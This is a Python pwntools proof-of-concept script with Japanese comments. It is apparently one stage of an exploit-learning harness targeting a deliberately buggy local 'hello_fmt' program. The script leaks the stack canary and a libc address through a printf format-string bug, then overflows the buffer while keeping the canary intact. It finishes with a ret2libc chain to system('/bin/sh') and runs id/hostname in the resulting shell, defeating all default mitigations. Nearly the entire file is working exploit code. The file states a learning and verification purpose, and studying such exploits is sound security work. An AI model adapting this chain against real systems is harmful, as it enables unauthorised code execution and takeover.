"""exploit_fmt.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""
hello_fmt (printf(buf) の書式文字列バグ) に対する PoC。

対象: cc -Wall -o hello_fmt hello_fmt.c
      → Full RELRO / Stack Canary / NX / PIE、加えて ASLR(=2) も有効
      （= デフォルト防御フル。何も外していない！）

素の hello は「リークの口が無い」ために、このデフォルト防御の下では RCE に届かなかった
(exploit_default.py 参照)。hello_fmt は printf(buf) という “真のリーク口” を 1 つ持つだけ。
それだけで全部の防御が連鎖的に剥がれる:

  1) 書式文字列 %N$p で「カナリア」と「libc 上の戻りアドレス」をリーク
     - ループ(while scanf)のおかげで EOF 無しに何度でもリークできる
     - カナリアは %39$、libc 戻りは %41$(libc base からの固定オフセット 0x2a601)
  2) リークしたカナリアを正しい位置に埋めたままバッファオーバーフローする
     → __stack_chk_fail を回避して saved RIP を奪える
     - printf(buf) は payload を解釈し得るが、カナリア LSB=0x00 でちょうど止まるため安全
  3) saved RIP に ret2libc(system("/bin/sh")) を置く
     - libc base が分かっているので system / "/bin/sh" / pop rdi を解決できる
  4) PTY のソフト EOF(Ctrl-D)でループを抜けて発火 → fd 0 は開いたままなので対話シェル

学習・検証目的のみ。自分が管理する環境でのみ使用すること。
"""




BIN = "hello_fmt"
OFF_CANARY = 264          # gdb: buf→canary
OFF_RIP = 280             # gdb: buf→saved RIP
# libc のベースはこの段階では /proc/<pid>/maps から取る（定数は使わない）
# canonical PTY 経由で送るので避けるバイト = scanf 空白 + VEOF(0x04)
BAD = b"\t\n\x0b\x0c\r \x04"






def attempt(libc):
    m, s = pty.openpty()
    set_tty_canonical(s)   # ^D を EOF として使う（raw だと read が 0 を返さない）
    p = subprocess.Popen(argv(BIN), stdin=s, stdout=s, stderr=s, close_fds=True)
    # 親は slave を持たない。持ち続けると子が死んでも master に EOF/EIO が来ず、
    # read_for が自分のタイムアウトまで待ってしまう（実測: 子の死後 180 秒 blocked）。
    os.close(s)

    # --- 1) 書式文字列でリーク（ループ中なので EOF 不要）---
    os.write(m, b"%39$p.%41$p\n")
    time.sleep(0.15)
    line = read_for(m).split(b"\n")[0]
    try:
        canary_s, libcret_s = line.split(b".")
        canary = int(canary_s, 16)
        libc_ret = int(libcret_s, 16)
    except Exception:
        p.kill(); os.close(m); return None, "leak parse"
    if canary & 0xFF != 0:            # canary の LSB は 00
        p.kill(); os.close(m); return None, "leak sanity"

    libc_addr = libc_base(p.pid)      # ゲストの libc は qemu プロセスの maps から取る
    if libc_addr is None:
        p.kill(); os.close(m); return None, "no libc base"
    # リークした戻り先が libc の内側にあること。以前は `libc_ret >> 40 == 0x7FFF` で
    # 判定していたが、0x7fff... でも 0x7f になるので**決して真にならない**死んだ検査だった
    # （スタックも libc も 0x7f 帯なので、上位バイトでは区別できない）。
    if not (0 <= libc_ret - libc_addr < 0x400000):
        p.kill(); os.close(m); return None, "leak outside libc"

    libc.address = libc_addr
    if libc.address & 0xFFF:
        p.kill(); os.close(m); return None, "base unaligned"

    rop = ROP(libc)
    pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
    ret = rop.find_gadget(["ret"])[0]
    system = libc.sym["system"]
    binsh = next(libc.search(b"/bin/sh\x00"))

    # --- 2) 正しいカナリアを埋めたままオーバーフロー → 3) ret2libc ---
    payload = flat(
        b"A" * OFF_CANARY,
        p64(canary),            # ← リークしたカナリアでそのまま埋める(検知回避)
        p64(libc.address),      # saved rbp (有効な可読アドレスにしておく)
        p64(pop_rdi), p64(binsh), p64(ret), p64(system),  # system("/bin/sh")
    )
    if any(b in BAD for b in payload):
        p.kill(); os.close(m); return None, "badchars(retry)"

    os.write(m, payload + b"\n")   # トークン投入(scanf=1, printf は canary LSB=00 で停止)
    time.sleep(0.15)
    os.write(m, b"\x04")           # Ctrl-D → ループ脱出 → main ret → ret2libc
    time.sleep(0.3)

    # --- 4) 対話シェルへコマンド送出(スペース可) ---
    # ${IFS} で送る（題材の echo では "MARKER${IFS}OK" のままなので偽陽性にならない）
    os.write(m, f"id;hostname;echo${{IFS}}{stage_marker(5)}${{IFS}}OK\n".encode())
    time.sleep(0.4)
    out = read_for(m, 0.6)
    p.kill(); os.close(m)

    if f"{stage_marker(5)} OK".encode() in out or b"uid=" in out:
        return (libc.address, canary, out), None
    return None, "no shell"


def main():
    elf = ELF(binary(BIN), checksec=False)
    libc = libc_elf()
    for i in range(20):
        res, err = attempt(libc)
        if res:
            base, canary, out = res
            log.success("leaked canary = %#x", canary)
            log.success("libc base     = %#x", base)
            log.success("デフォルト防御フル(Canary/NX/PIE/Full RELRO/ASLR)を破って得たシェル(try %d):\n%s",
                        i, out.decode(errors="replace").strip())
            return True
        log.info("try %d: %s", i, err)
    # log.error は例外を投げるので、失敗はログを出して False を返す
    log.failure("20 回試してシェルに届かなかった")
    return False


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    以前は main() が成功時に None を返し、run() の「None は成功」で畳んでいたため、
    **シェルを取れていなくても PASS** していた（echo 由来の marker と合わせて二重の偽陽性）。
    いまは main() が bool を返す。
    """
    return bool(main())
